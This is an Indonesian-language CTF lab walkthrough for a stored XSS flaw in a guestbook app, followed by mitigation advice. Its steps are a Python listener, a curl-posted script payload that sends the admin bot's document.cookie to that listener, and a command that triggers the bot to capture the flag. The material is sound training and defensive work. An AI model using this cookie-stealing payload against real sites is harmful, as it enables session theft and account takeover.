# Walkthrough — Stored XSS Buku Tamu

1. Start lab: `BASE=http://127.0.0.1:<port>`.

2. Jalankan listener lokal (terminal terpisah):

   ```python
   # listener.py
   from http.server import BaseHTTPRequestHandler, HTTPServer
   class H(BaseHTTPRequestHandler):
       def do_GET(self):
           print("TERTANGKAP:", self.path, flush=True)
           self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
       def log_message(self, *a): pass
   HTTPServer(("127.0.0.1", 9000), H).serve_forever()
   ```

   ```bash
   python3 listener.py
   ```

3. Kirim payload XSS (perhatikan escaping JSON):

   ```bash
   curl -s -X POST "$BASE/api/guestbook" -H 'Content-Type: application/json' -d '{
     "author":"tamu",
     "content":"<script>new Image().src=\"http://127.0.0.1:9000/?c=\"+encodeURIComponent(document.cookie)</script>"
   }'
   ```

4. Picu admin bot:

   ```bash
   curl -s -X POST "$BASE/api/report"
   ```

   Bot membuka `/admin`, skrip dieksekusi, dan listener menerima request seperti
   `/?c=admin_flag=LKS{...}`. Decode URL-nya untuk mendapatkan `LKS{...}`.

5. Submit flag.

# Catatan lab

- Bot membutuhkan Node + Playwright + Chromium yang disiapkan `scripts/setup.sh`.
- Jika `/api/report` mengembalikan 503, jalankan `bash scripts/setup.sh` lalu coba lagi.
- Jika listener belum menangkap apa pun, pastikan payload tersimpan (GET /api/guestbook)
  dan listener masih berjalan sebelum memanggil `/api/report`.

# Mitigasi

- Escape konten pengguna saat dirender (mis. `markupsafe.escape`), atau sanitasi dengan allowlist.
- Set cookie admin dengan `HttpOnly=True`, `SameSite=Strict` (dan `Secure` di HTTPS).
- Tambahkan CSP `default-src 'self'; script-src 'self'` agar script inline tidak dieksekusi.
- Pisahkan browser bot dari cookie/data sensitif nyata; gunakan domain terisolasi.
